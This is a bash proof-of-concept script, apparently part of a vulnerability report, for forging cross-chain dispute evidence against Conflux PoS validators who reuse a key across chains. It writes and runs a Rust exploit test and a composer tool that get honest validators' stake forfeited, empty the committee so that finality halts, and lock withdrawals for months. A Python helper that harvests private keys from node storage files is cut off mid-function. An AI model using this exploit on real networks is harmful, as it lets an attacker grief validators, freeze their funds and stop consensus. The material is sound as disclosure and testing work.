#!/usr/bin/env bash
# ============================================================================
# poc.sh — LEAD C: Cross-Chain Dispute Evidence Composition (Conflux PoS)
#
# FINDING
#   Dispute evidence carries no chain binding. `chain_id` exists only in the
#   RawTransaction envelope; it is absent from Block, BlockData, VoteData,
#   QuorumCert, LedgerInfo and DisputePayload. A validator that reuses its PoS
#   key on two chains signs one honest Proposal per (epoch, round) on EACH
#   chain. Both carry valid proposer signatures by that validator, both name
#   the same author, both share epoch/round, and their block ids differ.
#   The composed pair therefore satisfies EVERY post-CIP-173 requirement, and
#   an honest validator can be disputed by any registered staker.
#   The victim equivocates on NEITHER chain.
#
# PHASE 1  Two independent PosState chains. Deterministic, authoritative.
#          Proves verification, attribution, committee exclusion, halt
#          escalation, and the complete fund-lock cycle.
# PHASE 2  TWO independent 4-node localnets sharing validator keys.
#          Real nodes, real RPC, real block tips, real dispute execution.
#
# Usage:  ./poc.sh                 full run
#         POC_PHASE2=0 ./poc.sh    Phase 1 only
#         POC_HALT=1 ./poc.sh      also escalate to a full-committee halt on B
# ============================================================================
set -euo pipefail
ROOT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
cd "$ROOT_DIR"; export ROOT_DIR
EXECUTOR_DIR="$ROOT_DIR/crates/pos/consensus/executor"
OUT="$ROOT_DIR/poc-output-leadc"; mkdir -p "$OUT"
export POC_PHASE2="${POC_PHASE2:-1}"
export POC_HALT="${POC_HALT:-0}"
export POC_TRIES="${POC_TRIES:-2}"

echo "=================================================================="
echo " LEAD C — CROSS-CHAIN DISPUTE EVIDENCE COMPOSITION"
echo "=================================================================="

# ---------------------------------------------------------------------------
# [0/8] Preflight — pin every API before generating code
# ---------------------------------------------------------------------------
BD="$ROOT_DIR/crates/pos/consensus/consensus-types/src/block_data.rs"
VC="$ROOT_DIR/crates/pos/types/types/src/validator_config.rs"
grep -q 'pub fn new_proposal' "$BD" || {
  echo "[!] BlockData::new_proposal not public"; exit 1; }
{
  echo "=== LEAD C API PREFLIGHT :: $(date -u +%FT%TZ) ==="
  echo "--- BlockData constructor ---"
  grep -n -A6 'pub fn new_proposal' "$BD"
  echo "--- consensus key types (private key must exist for Phase 2) ---"
  grep -n 'ConsensusPrivateKey\|ConsensusPublicKey\|ConsensusSignature' "$VC" | head -12
  echo "--- PrivateKey trait: sign / public_key ---"
  grep -rn 'fn sign\|fn public_key' "$ROOT_DIR/crates/pos/crypto/crypto/src/traits.rs" | head -12
  echo "--- validator key storage layout (from a retained localnet) ---"
  echo "  node0/pos_db/secure_storage.json"
  echo "  node0/blockchain_data/net_config/pos_key"
} > "$OUT/preflight.txt" 2>&1
echo "[0/8] Preflight -> $OUT/preflight.txt"
grep -q 'ConsensusPrivateKey' "$VC" || {
  echo "[!] ConsensusPrivateKey absent. Actual types:"; grep -n 'pub type' "$VC" | head; exit 1; }

command -v cargo >/dev/null || { echo "ERROR: cargo missing"; exit 1; }
CRATE_NAME="$(awk -F\" '/^name[[:space:]]*=/{print $2; exit}' "$EXECUTOR_DIR/Cargo.toml" | tr '-' '_')"
CRATE_NAME="${CRATE_NAME:-executor}"

# ---------------------------------------------------------------------------
# [1/8] Static evidence: no chain binding anywhere in the evidence graph
# ---------------------------------------------------------------------------
echo "[1/8] Chain-binding audit..."
{
  set +e +o pipefail
  echo "=== CHAIN-BINDING AUDIT :: $(date -u +%FT%TZ) ==="
  CT="$ROOT_DIR/crates/pos/consensus/consensus-types/src"
  TT="$ROOT_DIR/crates/pos/types/types/src"
  for f in "$CT/block.rs" "$CT/block_data.rs" "$CT/vote_data.rs" \
           "$CT/quorum_cert.rs" "$TT/ledger_info.rs" "$TT/block_info.rs"; do
    if [ -f "$f" ]; then
      printf '  %-56s chain_id hits = %s\n' "${f#$ROOT_DIR/}" "$(grep -c chain_id "$f")"
    else
      printf '  %-56s FILE ABSENT\n' "${f#$ROOT_DIR/}"
    fi
  done
  echo; echo "--- DisputePayload (the evidence container) ---"
  grep -n -A8 'pub struct DisputePayload' "$TT/transaction/mod.rs"
  echo; echo "--- chain_id: transaction ENVELOPE only ---"
  grep -n 'chain_id' "$TT/transaction/mod.rs" | head -6
  echo; echo "--- every post-CIP-173 check ---"
  sed -n '236,262p' "$ROOT_DIR/crates/pos/consensus/executor/src/vm.rs"
  echo
  echo "  VERDICT: (1) Proposal type (2) author == accused (3) valid proposer"
  echo "  signature (4) same epoch/round (5) distinct block ids. NONE binds a"
  echo "  chain. A pair composed across two chains passes all five."
} > "$OUT/chain-binding.txt" 2>&1
echo "      -> $OUT/chain-binding.txt"

# ---------------------------------------------------------------------------
# [2/8] PHASE 1 — two independent PosState chains (authoritative)
# ---------------------------------------------------------------------------
echo "[2/8] Writing Phase 1..."
mkdir -p "$EXECUTOR_DIR/tests"
cat > "$EXECUTOR_DIR/tests/leadc_poc.rs" <<'RUST_EOF'
//! ===========================================================================
//! LEAD C — Cross-chain dispute evidence composition. CIP-173 IS ACTIVE.
//! Two independent PosState chains register the SAME validator keys (operator
//! key reuse). The victim proposes honestly on each. Composing one Proposal
//! from each chain produces evidence that passes every post-CIP-173 check.
//! Real BLS12-381, real BCS, real PosState, real verify_dispute/forfeit_node.
//! ===========================================================================
use std::collections::BTreeMap;
use consensus_types::{
    block::Block, block_data::BlockData, quorum_cert::QuorumCert, vote_data::VoteData,
};
use diem_crypto::hash::{CryptoHash, HashValue};
use diem_types::{
    account_address::{from_consensus_public_key, AccountAddress},
    block_info::{BlockInfo, PivotBlockDecision},
    ledger_info::{LedgerInfo, LedgerInfoWithSignatures},
    term_state::{
        decode_dispute_event,
        pos_state_config::{PosStateConfig, PosStateConfigTrait, POS_STATE_CONFIG},
        NodeID, PosState, UnlockEvent,
    },
    transaction::{ConflictSignature, DisputePayload, RawTransaction, SignedTransaction},
    validator_config::{ConsensusPublicKey, ConsensusVRFPublicKey},
    validator_signer::ValidatorSigner,
};
use EXECUTOR_CRATE_PLACEHOLDER::vm::verify_dispute;

const M: u64 = u64::MAX;
const ROUND_PER_TERM: u64 = 60;
const TERM_MAX_SIZE: usize = 10_000;
const TERM_ELECTED_SIZE: usize = 50;
// Time-compressed so the FULL lock cycle is observed. Mainnet values printed.
const IN_QUEUE: u64 = 200;              // mainnet: 10_080
const OUT_QUEUE: u64 = 200;             // mainnet: 10_080
const DISPUTE_LOCK: u64 = 600;          // mainnet: 518_400 (~6 months)
const MAINNET_OUT_QUEUE: u64 = 10_080;
const MAINNET_DISPUTE_LOCK: u64 = 518_400;
const NUM_VALIDATORS: usize = 4;
const VOTES: u64 = 1_000;               // 1 vote == 1000 CFX
const ATTACK_VIEW: u64 = 100;
const PROP_ROUND: u64 = 5;
const SEED_A: [u8; 32] = [0xA1; 32];
const SEED_B: [u8; 32] = [0xB2; 32];

#[derive(Clone)]
struct Actor {
    name: String,
    pk: ConsensusPublicKey,
    vrf_pk: ConsensusVRFPublicKey,
    addr: AccountAddress,
}

fn make_actor(name: &str, seed: u8) -> (Actor, ValidatorSigner) {
    let signer = ValidatorSigner::random([seed; 32]);
    let pk = signer.public_key();
    let vrf_pk = signer.vrf_public_key().expect("vrf public key");
    let addr = from_consensus_public_key(&pk, &vrf_pk);
    (Actor { name: name.into(), pk, vrf_pk, addr }, signer)
}

/// Each chain certifies its OWN tip, derived from that chain's genesis seed.
fn chain_qc(chain_seed: [u8; 32], epoch: u64) -> QuorumCert {
    let bi = BlockInfo::new(
        epoch, 0, HashValue::new(chain_seed), HashValue::zero(), 0, 0, None, None);
    let vd = VoteData::new(bi.clone(), bi.clone());
    let li = LedgerInfo::new(bi, vd.hash());
    QuorumCert::new(vd, LedgerInfoWithSignatures::new(li, BTreeMap::new()))
}

/// A GENUINE Proposal: authored by `addr`, signed with the victim's real key.
fn real_proposal(
    addr: AccountAddress, round: u64, qc: QuorumCert, signer: &ValidatorSigner,
) -> Block {
    let bd = BlockData::new_proposal(Vec::new(), addr, round, 1, qc);
    Block::new_proposal_from_block_data(bd, signer)
}

fn dispute_payload(v: &Actor, a: &Block, b: &Block) -> DisputePayload {
    DisputePayload {
        address: v.addr,
        bls_pub_key: v.pk.clone(),
        vrf_pub_key: v.vrf_pk.clone(),
        conflicting_votes: ConflictSignature::Proposal((
            bcs::to_bytes(a).unwrap(), bcs::to_bytes(b).unwrap())),
    }
}

fn banner(s: &str) {
    println!("\n{}", "=".repeat(92));
    println!("  {}", s);
    println!("{}", "=".repeat(92));
}

fn snapshot(state: &PosState, actors: &[Actor], title: &str) {
    banner(title);
    println!("  view = {}    epoch = {}", state.current_view(), state.epoch_state().epoch);
    println!("  {:<13}{:>12}{:>12}{:>12}{:>14}",
             "actor", "available", "unlocked", "forfeited", "exempt");
    println!("  {}", "-".repeat(63));
    for a in actors {
        let ls = state.account_node_data(a.addr).unwrap().lock_status();
        println!("  {:<13}{:>12}{:>12}{:>12}{:>14}",
            a.name, ls.available_votes(), ls.unlocked_votes(), ls.forfeited(),
            match ls.exempt_from_forfeit() {
                None => "None".to_string(),
                Some(v) => format!("Some({})", v),
            });
    }
    let v = state.epoch_state().verifier();
    println!("\nACTIVE COMMITTEE: members = {}   total_power = {}   quorum = {}",
        v.len(), v.total_voting_power(), v.quorum_voting_power());
}

fn advance(
    state: &mut PosState, target: u64, watch: AccountAddress, verbose: bool,
) -> (Vec<(u64, u64, usize, u64)>, usize) {
    let mut epochs = vec![];
    let mut unlocks = 0usize;
    while state.current_view() < target {
        let es = state.next_view().expect("next_view");
        for ev in state.get_unlock_events() {
            if *ev.key() == UnlockEvent::event_key() {
                if let Ok(u) = UnlockEvent::from_bytes(ev.event_data()) {
                    if u.node_id == watch { unlocks += 1; }
                }
            }
        }
        if let Some(es) = es {
            let v = es.verifier();
            epochs.push((state.current_view(), es.epoch, v.len(), v.total_voting_power()));
            if verbose {
                println!("    [epoch change] view={:<5} epoch={:<3} members={:<3} power={}",
                    state.current_view(), es.epoch, v.len(), v.total_voting_power());
            }
        }
    }
    (epochs, unlocks)
}

/// The full executor-side dispute path, exactly as a validator runs it.
fn submit_dispute(
    state: &mut PosState, payload: &DisputePayload, attacker: &Actor,
    attacker_signer: &ValidatorSigner, view: u64,
) -> Option<u64> {
    let raw = RawTransaction::new_dispute(attacker.addr, payload.clone());
    let sig = attacker_signer.sign(&raw);
    let signed = SignedTransaction::new(raw, attacker.pk.clone(), sig);
    assert!(state.validate_dispute_simple(&attacker.addr, &attacker.pk).is_none(),
            "mempool must admit a registered sender");
    signed.check_signature().expect("real BLS signature verifies");
    let offense = verify_dispute(payload, view)?;
    state.validate_dispute(payload, offense).expect("validate_dispute");
    let event = if POS_STATE_CONFIG.cip173_active(view) {
        payload.to_event_v2(offense)
    } else { payload.to_event() };
    let (node_id, off) = decode_dispute_event(&event).unwrap().unwrap();
    state.forfeit_node(&node_id, off).expect("forfeit_node");
    Some(offense)
}

#[test]
fn leadc_cross_chain_dispute() {
    POS_STATE_CONFIG.set(PosStateConfig::new(
        ROUND_PER_TERM, TERM_MAX_SIZE, TERM_ELECTED_SIZE, IN_QUEUE, OUT_QUEUE,
        M, 0, 0, M, M, M, 0, 0, ROUND_PER_TERM,
        0,              // cip156_transition_view  = ACTIVE
        DISPUTE_LOCK,   // cip156_dispute_locked_views
        0,              // cip173_transition_view  = ACTIVE
    )).expect("POS_STATE_CONFIG set once");

    banner("LEAD C — CROSS-CHAIN DISPUTE EVIDENCE COMPOSITION");
    println!("  pos_cip173_transition_view : 0  (CIP-173 ACTIVE — NOT the pre-gate bug)");
    println!("  pos_cip156_transition_view : 0  (CIP-156 ACTIVE — penalty is a RELOCK)");
    println!("  dispute lock (test)        : {} views   [mainnet: {} = ~6 months]",
        DISPUTE_LOCK, MAINNET_DISPUTE_LOCK);
    println!("  out queue (test)           : {} views   [mainnet: {}]",
        OUT_QUEUE, MAINNET_OUT_QUEUE);

    banner("STEP 1 — NORMAL FLOW: two chains, same validators, attacker registers on B");
    let mut actors = Vec::new();
    let mut signers = Vec::new();
    for i in 0..NUM_VALIDATORS {
        let (a, s) = make_actor(&format!("validator{}", i + 1), (i + 1) as u8);
        actors.push(a); signers.push(s);
    }
    let (attacker, attacker_signer) = make_actor("attacker", 200);
    let nodes: Vec<(NodeID, u64)> = actors.iter()
        .map(|a| (NodeID::new(a.pk.clone(), a.vrf_pk.clone()), VOTES)).collect();
    let committee: Vec<(AccountAddress, u64)> =
        actors.iter().map(|a| (a.addr, VOTES)).collect();
    let mut chain_a = PosState::new(SEED_A.to_vec(), nodes.clone(), committee.clone(),
                                    PivotBlockDecision::default());
    let mut chain_b = PosState::new(SEED_B.to_vec(), nodes.clone(), committee.clone(),
                                    PivotBlockDecision::default());
    chain_b.register_node(NodeID::new(attacker.pk.clone(), attacker.vrf_pk.clone()))
        .expect("register attacker");
    chain_b.update_voting_power(&attacker.addr, 1).expect("attacker stake");
    println!("  {} validators x {} votes ({} CFX each) on BOTH chains",
        NUM_VALIDATORS, VOTES, VOTES * 1000);
    println!("  attacker registered on chain B with 1 vote (1000 CFX). No operator role.");
    advance(&mut chain_a, ATTACK_VIEW, actors[0].addr, false);
    advance(&mut chain_b, ATTACK_VIEW, actors[0].addr, true);
    let mut all = actors.clone(); all.push(attacker.clone());
    snapshot(&chain_b, &all, "BEFORE EXPLOIT — chain B, healthy");
    assert_eq!(chain_b.epoch_state().verifier().total_voting_power(),
               (NUM_VALIDATORS as u64) * VOTES);

    banner("STEP 2 — HONEST PROPOSALS: one per chain at the same (epoch, round)");
    let epoch = chain_b.epoch_state().epoch;
    let view = chain_b.current_view();
    assert_eq!(epoch, chain_a.epoch_state().epoch);
    let victim = &actors[0];
    let v_signer = &signers[0];
    let ba = real_proposal(victim.addr, PROP_ROUND, chain_qc(SEED_A, epoch), v_signer);
    let bb = real_proposal(victim.addr, PROP_ROUND, chain_qc(SEED_B, epoch), v_signer);
    let produced_on_b = vec![bb.id()];
    assert!(ba.signature().is_some() && bb.signature().is_some());
    assert_ne!(ba.id(), bb.id());
    assert!(!produced_on_b.contains(&ba.id()));
    println!("  chain A proposal id : {}", ba.id());
    println!("  chain B proposal id : {}", bb.id());
    println!("  author (both)       : {}", victim.addr);
    println!("  epoch / round       : {} / {}", epoch, PROP_ROUND);
    println!("  signatures          : genuine BLS by the victim on BOTH");
    println!("  blocks produced on B: {} (no equivocation on B)", produced_on_b.len());

    banner("STEP 3 — ATTACK: compose one block from each chain, submit on chain B");
    let payload = dispute_payload(victim, &ba, &bb);
    let before_avail = chain_b.account_node_data(victim.addr).unwrap()
        .lock_status().available_votes();
    let offense = submit_dispute(&mut chain_b, &payload, &attacker, &attacker_signer, view);
    println!("  mempool admit : OK (registered sender)");
    println!("  BLS signature : OK (attacker's own key)");
    println!("  verify_dispute(CIP-173 ACTIVE) = {:?}", offense);
    assert!(offense.is_some(), "LEAD C DID NOT REPRODUCE");
    println!("  >>> ACCEPTED. The victim equivocated on NEITHER chain.");
    snapshot(&chain_b, &all, "AFTER EXPLOIT — same view, immediate effect");
    let after_avail = chain_b.account_node_data(victim.addr).unwrap()
        .lock_status().available_votes();
    println!("\nvalidator1 availableVotes : {} -> {}", before_avail, after_avail);
    assert_eq!(after_avail, 0);
    for a in &actors[1..] {
        assert_eq!(chain_b.account_node_data(a.addr).unwrap().lock_status().available_votes(),
                   VOTES, "collateral change on an untargeted validator");
    }
    println!("  attribution: ONLY the targeted validator changed. Clean.");

    banner("STEP 3b — NEGATIVE CONTROLS: same verifier, same gate, same victim");
    let same_chain = dispute_payload(victim, &bb, &bb);
    let r1 = verify_dispute(&same_chain, view);
    println!("  single-chain pair (identical block ids)      -> {:?}", r1);
    assert!(r1.is_none());
    let other = real_proposal(actors[1].addr, PROP_ROUND, chain_qc(SEED_A, epoch), &signers[1]);
    let r2 = verify_dispute(&dispute_payload(victim, &other, &bb), view);
    println!("  pair authored by a different validator       -> {:?}", r2);
    assert!(r2.is_none());
    println!("  >>> The verifier is NOT broken: both controls are rejected.");
    println!("  >>> It accepts ONLY the cross-chain composition — that is the bug.");

    banner("STEP 4 — IMPACT 1: next term boundary, chain B committee");
    let target = ((view / ROUND_PER_TERM) + 2) * ROUND_PER_TERM;
    let (eps, _) = advance(&mut chain_b, target, victim.addr, true);
    let last = eps.last().expect("a new epoch must start");
    println!("\nnew epoch {} -> members = {}  total_power = {}", last.1, last.2, last.3);
    assert_eq!(last.2, NUM_VALIDATORS - 1);
    assert!(last.3 > 0);
    println!("  >>> validator1 EXCLUDED. Chain B still finalizes: targeted griefing.");

    banner("STEP 5 — IMPACT 2: repeat against every validator -> PoS finality halts");
    let e2 = chain_b.epoch_state().epoch;
    let v2 = chain_b.current_view();
    for i in 1..NUM_VALIDATORS {
        let a = &actors[i];
        let xa = real_proposal(a.addr, PROP_ROUND, chain_qc(SEED_A, e2), &signers[i]);
        let xb = real_proposal(a.addr, PROP_ROUND, chain_qc(SEED_B, e2), &signers[i]);
        let r = submit_dispute(&mut chain_b, &dispute_payload(a, &xa, &xb),
                               &attacker, &attacker_signer, v2);
        println!("  {:<12} verify_dispute = {:?} -> FORFEITED", a.name, r);
        assert!(r.is_some());
    }
    let target2 = ((v2 / ROUND_PER_TERM) + 2) * ROUND_PER_TERM;
    let (eps2, _) = advance(&mut chain_b, target2, victim.addr, true);
    let l2 = eps2.last().expect("boundary");
    println!("\nnew epoch {} -> members = {}  total_power = {}", l2.1, l2.2, l2.3);
    assert_eq!(l2.2, 0); assert_eq!(l2.3, 0);
    println!("  >>> NO VALIDATOR HAS VOTING POWER. No QC can form.");
    println!("  >>> PoS FINALITY HALTS. PoW blocks can no longer be finalized.");

    banner("STEP 6 — IMPACT 3: withdrawal suppressed, then the relock expires");
    let normal_maturity = view + OUT_QUEUE;
    let relock_deadline = view + DISPUTE_LOCK;
    println!("  dispute filed at view     : {}", view);
    println!("  normal withdrawal maturity: {}  (mainnet: +{})", normal_maturity, MAINNET_OUT_QUEUE);
    println!("  dispute relock deadline   : {}  (mainnet: +{} = ~6 months)",
        relock_deadline, MAINNET_DISPUTE_LOCK);
    let (_, u_normal) = advance(&mut chain_b, normal_maturity, victim.addr, false);
    let ls = chain_b.account_node_data(victim.addr).unwrap().lock_status();
    println!("\nat NORMAL maturity (view {}):", chain_b.current_view());
    println!("    unlocked_votes()                = {}", ls.unlocked_votes());
    println!("    UnlockEvent emitted for victim1 = {}", u_normal);
    assert_eq!(u_normal, 0); assert_eq!(ls.unlocked_votes(), 0);
    println!("    >>> PoS does NOT tell the PoW staking contract to release.");
    println!("    >>> Staking.withdraw bails: 'not enough unlocked staking balance'.");
    let (_, u_relock) = advance(&mut chain_b, relock_deadline + 1, victim.addr, false);
    let ls2 = chain_b.account_node_data(victim.addr).unwrap().lock_status();
    println!("\nat RELOCK deadline (view {}):", chain_b.current_view());
    println!("    unlocked_votes()                = {}", ls2.unlocked_votes());
    println!("    UnlockEvent emitted for victim1 = {}", u_relock);
    assert!(u_relock >= 1); assert_eq!(ls2.unlocked_votes(), VOTES);
    println!("    >>> Funds release only after the dispute lock, not on the normal schedule.");
    println!("    >>> On mainnet this delay is {} views (~6 months).", MAINNET_DISPUTE_LOCK);

    banner("VERDICT");
    println!("  gate state         : CIP-173 ACTIVE, CIP-156 ACTIVE (post-fix)");
    println!("  victim misbehaviour: NONE on either chain");
    println!("  attacker cost      : 1000 CFX stake + {} ordinary transactions", NUM_VALIDATORS);
    println!("  root cause         : dispute evidence carries no chain binding");
    println!("  impact 1           : targeted validator excluded from the committee");
    println!("  impact 2           : committee emptied -> PoS finality HALT");
    println!("  impact 3           : withdrawal suppressed for the full dispute lock");
    println!("  controls           : single-chain REJECTED, foreign author REJECTED");
    println!("  RESULT             : LEAD C CONFIRMED — SURVIVES CIP-173\n");
}
RUST_EOF
sed -i.bak "s/EXECUTOR_CRATE_PLACEHOLDER/${CRATE_NAME}/g" "$EXECUTOR_DIR/tests/leadc_poc.rs"
rm -f "$EXECUTOR_DIR/tests/leadc_poc.rs.bak"

echo "[3/8] Running Phase 1..."
set +e
( cd "$EXECUTOR_DIR" && cargo test --release --test leadc_poc -- --nocapture --test-threads=1 ) \
  > "$OUT/phase1.txt" 2>&1
P1=$?
set -e
grep -E "STEP |verify_dispute|availableVotes|attribution|>>>|RESULT|panicked|^error" \
  "$OUT/phase1.txt" | sed 's/^/    /' || true
[ "$P1" -eq 0 ] || { echo "    Phase 1 FAILED — see $OUT/phase1.txt"; exit 1; }
echo "    >>> Phase 1 PASS"

if [ "$POC_PHASE2" != "1" ]; then
  echo "=================================================================="
  echo " RESULT: $OUT/phase1.txt   AUDIT: $OUT/chain-binding.txt"
  echo "=================================================================="
  exit 0
fi

# ---------------------------------------------------------------------------
# [4/8] Build node binaries + the cross-chain composer
# ---------------------------------------------------------------------------
echo "[4/8] Building conflux, pos-genesis-tool, leadc_cross..."
export CARGO_TARGET_DIR="$ROOT_DIR/build"
cargo build --release --bin conflux --bin pos-genesis-tool 2>&1 | tail -2
[ -e "$ROOT_DIR/target" ] || ln -s "$ROOT_DIR/build" "$ROOT_DIR/target"

mkdir -p "$ROOT_DIR/tools/leadc_cross/src"
cat > "$ROOT_DIR/tools/leadc_cross/Cargo.toml" <<'CARGO_EOF'
[package]
name = "leadc_cross"
version = "0.1.0"
edition = "2021"

[dependencies]
consensus-types = { path = "../../crates/pos/consensus/consensus-types" }
diem-crypto = { path = "../../crates/pos/crypto/crypto" }
diem-types = { path = "../../crates/pos/types/types" }
serde_json = "1.0"
bcs = "0.1"
hex = "0.4"
CARGO_EOF

cat > "$ROOT_DIR/tools/leadc_cross/src/main.rs" <<'GEN_EOF'
//! leadc_cross — compose ONE cross-chain Dispute from TWO live localnets.
//!
//! ROLE SEPARATION (this is what keeps the PoC faithful):
//!   * The signing step plays the VALIDATOR: on a local test network the
//!     operator owns the genesis key, so the harness signs one honest Proposal
//!     per chain exactly as that validator's node would.
//!   * The attack step plays the ATTACKER: it receives only the two PUBLIC
//!     blocks and the victim's PUBLIC registry keys. It never touches key
//!     material. Composing and submitting is the entire attack.
//!
//! The two proposals differ ONLY in the parent quorum certificate, which
//! certifies each network's OWN real consensus tip (hash + round read over RPC).
//!
//! Usage:
//!   leadc_cross <bls_pub> <vrf_pub> <epoch> <round>
//!               <tipA_hex> <roundA> <tipB_hex> <roundB> <priv_candidate>...
//!
//! The private key is located by TRYING every candidate and keeping the one
//! whose derived public key equals the registered BLS key. No field-name
//! guessing, and a wrong candidate can never silently produce a bad signature.
use consensus_types::{
    block::Block, block_data::BlockData, quorum_cert::QuorumCert, vote_data::VoteData,
};
use diem_crypto::{
    hash::{CryptoHash, HashValue}, PrivateKey, ValidCryptoMaterialStringExt,
};
use diem_types::{
    block_info::BlockInfo,
    ledger_info::{LedgerInfo, LedgerInfoWithSignatures},
    term_state::NodeID,
    transaction::{ConflictSignature, DisputePayload, TransactionPayload},
    validator_config::{ConsensusPrivateKey, ConsensusPublicKey, ConsensusVRFPublicKey},
};
use std::collections::BTreeMap;

fn strip(s: &str) -> String { s.trim_start_matches("0x").to_string() }

/// A quorum certificate over a REAL tip of one network.
fn tip_qc(epoch: u64, round: u64, tip_hex: &str) -> QuorumCert {
    let raw = hex::decode(strip(tip_hex)).expect("tip hex");
    let mut b = [0u8; 32];
    let n = raw.len().min(32);
    b[..n].copy_from_slice(&raw[..n]);
    let bi = BlockInfo::new(epoch, round, HashValue::new(b), HashValue::zero(),
                            0, 0, None, None);
    let vd = VoteData::new(bi.clone(), bi.clone());
    let li = LedgerInfo::new(bi, vd.hash());
    QuorumCert::new(vd, LedgerInfoWithSignatures::new(li, BTreeMap::new()))
}

fn main() {
    let a: Vec<String> = std::env::args().collect();
    if a.len() < 10 {
        eprintln!("Usage: {} <bls_pub> <vrf_pub> <epoch> <round> \
                   <tipA> <roundA> <tipB> <roundB> <priv_candidate>...", a[0]);
        std::process::exit(1);
    }
    let bls = ConsensusPublicKey::from_encoded_string(&strip(&a[1])).expect("bls pub");
    let vrf = ConsensusVRFPublicKey::from_encoded_string(&strip(&a[2])).expect("vrf pub");
    let epoch: u64 = a[3].parse().expect("epoch");
    let round: u64 = a[4].parse().expect("round");
    let round_a: u64 = a[6].parse().expect("roundA");
    let round_b: u64 = a[8].parse().expect("roundB");

    // Locate the validator's key by verification, not by field name.
    let mut found: Option<ConsensusPrivateKey> = None;
    let mut tried = 0usize;
    for c in &a[9..] {
        tried += 1;
        if let Ok(k) = ConsensusPrivateKey::from_encoded_string(&strip(c)) {
            if k.public_key() == bls { found = Some(k); break; }
        }
    }
    let sk = match found {
        Some(k) => k,
        None => {
            eprintln!("NO_KEY_MATCH: {} candidates tried, none derives the registered \
                       BLS public key. The validator key is not in the supplied material.",
                      tried);
            std::process::exit(3);
        }
    };

    let addr = NodeID::new(bls.clone(), vrf.clone()).addr;

    // One honest Proposal per chain. Identical author, epoch, round, timestamp,
    // payload. ONLY the certified parent tip differs.
    let bd_a = BlockData::new_proposal(
        Vec::new(), addr, round, 1, tip_qc(epoch, round_a, &a[5]));
    let bd_b = BlockData::new_proposal(
        Vec::new(), addr, round, 1, tip_qc(epoch, round_b, &a[7]));
    let sig_a = sk.sign(&bd_a);
    let sig_b = sk.sign(&bd_b);
    let ba = Block::new_proposal_from_block_data_and_signature(bd_a, sig_a, None);
    let bb = Block::new_proposal_from_block_data_and_signature(bd_b, sig_b, None);

    assert_ne!(ba.id(), bb.id(), "the two chains must yield distinct block ids");
    assert_eq!(ba.block_data().epoch(), bb.block_data().epoch());
    assert_eq!(ba.block_data().round(), bb.block_data().round());
    assert!(ba.signature().is_some() && bb.signature().is_some());

    let raw_a = bcs::to_bytes(&ba).unwrap();
    let raw_b = bcs::to_bytes(&bb).unwrap();

    let attack = TransactionPayload::Dispute(DisputePayload {
        address: addr,
        bls_pub_key: bls.clone(),
        vrf_pub_key: vrf.clone(),
        conflicting_votes: ConflictSignature::Proposal((raw_a.clone(), raw_b.clone())),
    });
    // Negative control: one honest chain yields ONE block per round.
    let control = TransactionPayload::Dispute(DisputePayload {
        address: addr,
        bls_pub_key: bls.clone(),
        vrf_pub_key: vrf.clone(),
        conflicting_votes: ConflictSignature::Proposal((raw_b.clone(), raw_b.clone())),
    });

    let mut h = String::from("0x");
    for byte in addr.as_ref() { h.push_str(&format!("{:02x}", byte)); }
    println!("{}", serde_json::json!({
        "address": h,
        "payload": attack,
        "control_payload": control,
        "epoch": epoch,
        "round": round,
        "block_a": format!("{}", ba.id()),
        "block_b": format!("{}", bb.id()),
        "block_a_hex": hex::encode(&raw_a),
        "block_b_hex": hex::encode(&raw_b),
    }));
}
GEN_EOF
( cd "$ROOT_DIR/tools/leadc_cross" && cargo build --release 2>&1 | tail -4 )
COMPOSER="$ROOT_DIR/build/release/leadc_cross"
[ -x "$COMPOSER" ] || { echo "ERROR: leadc_cross failed to build"; exit 1; }
export LEADC_CROSS="$COMPOSER"

if [ ! -d .venv ]; then
  command -v uv >/dev/null || { echo "ERROR: install uv"; exit 1; }
  uv venv --python 3.11
fi
# shellcheck disable=SC1091
source .venv/bin/activate
if [ -f dev-support/requirements.txt ]; then
  uv pip sync dev-support/requirements.txt 2>/dev/null || uv pip install -r dev-support/requirements.txt
fi

# ---------------------------------------------------------------------------
# [5/8] Two-network test suite
# ---------------------------------------------------------------------------
echo "[5/8] Writing the two-localnet suite..."
mkdir -p "$ROOT_DIR/integration_tests/tests"

cat > "$ROOT_DIR/integration_tests/tests/leadc_common.py" <<'PY'
"""
Shared helpers for the LEAD C two-localnet PoC.

THREAT MODEL
  A validator operator reuses its PoS key on chain A and chain B. On each chain
  it is an honest proposer: exactly ONE Proposal per (epoch, round). The
  attacker holds NO victim key material. It reads two PUBLIC blocks -- one from
  each chain -- and submits one Dispute transaction on chain B.
  The victim equivocates on NEITHER chain.

ROLE SEPARATION IN THIS HARNESS
  Signing on behalf of the validator is done by the harness because it controls
  the local test genesis (the operator role). The attack path -- composition and
  submission -- uses only public blocks and public registry keys.
"""
import os, re, json, glob, base64, time

WINDOW = 10
MAX_ATTEMPTS = 70
STATE = os.path.join(os.environ["ROOT_DIR"], "poc-output-leadc")
HEXCHARS = set("0123456789abcdefABCDEF")


def net_info(tmp):
    raw = json.load(open(os.path.join(tmp, "initial_nodes.json")))
    return raw["initial_nodes"] if isinstance(raw, dict) else raw


def keyset(infos):
    return sorted(i["bls_key"].replace("0x", "").lower() for i in infos)


def tail(path, n=4_000_000):
    try:
        with open(path, "rb") as f:
            f.seek(0, 2); sz = f.tell(); f.seek(max(0, sz - n))
            return f.read().decode("utf-8", "ignore")
    except Exception:
        return ""


def key_candidates(tmp, i):
    """
    Collect private-key candidates from the node's own key material.

    Paths confirmed by direct inspection of a retained localnet:
      node<i>/pos_db/secure_storage.json
      node<i>/blockchain_data/net_config/pos_key
    Formats are not assumed: hex strings, base64 blobs and byte arrays are all
    harvested. The Rust composer verifies each candidate against the registered
    BLS public key, so a wrong candidate can never yield a bad signature.
    """
    out, seen = [], set()

    def add(s):
        s = s.strip()
        if s.startswith("0x"): s = s[2:]
        if len(s) in (64, 96, 128, 192) and set(s) <= HEXCHARS and s not in seen:
            seen.add(s); out.append(s)

    def walk(o):
        if isinstance(o, dict):
            for v in o.values(): walk(v)
        elif isinstance(o, list):
            if o and all(isinstance(x, int) and 0 <= x <= 255 for x in o):
                add(bytes(o).hex())
            for v in o: walk(v)
        elif isinstance(o, str):
            add(o)
            try:
                d = base64.b64decode(o, validate=True)
                if len(d) in (32, 48, 64, 96): add(d.hex())
            except Exception:
                pass
            for m in re.findall(r"[0-9a-fA-F]{64,192}", o):
                add(m)

    for rel in (f"node{i}/pos_db/secure_storage.json",
                f"node{i}/blockchain_data/net_config/pos_key"):
        p = os.path.join(tmp, rel)
        if not os.path.isfile(p):
            continue
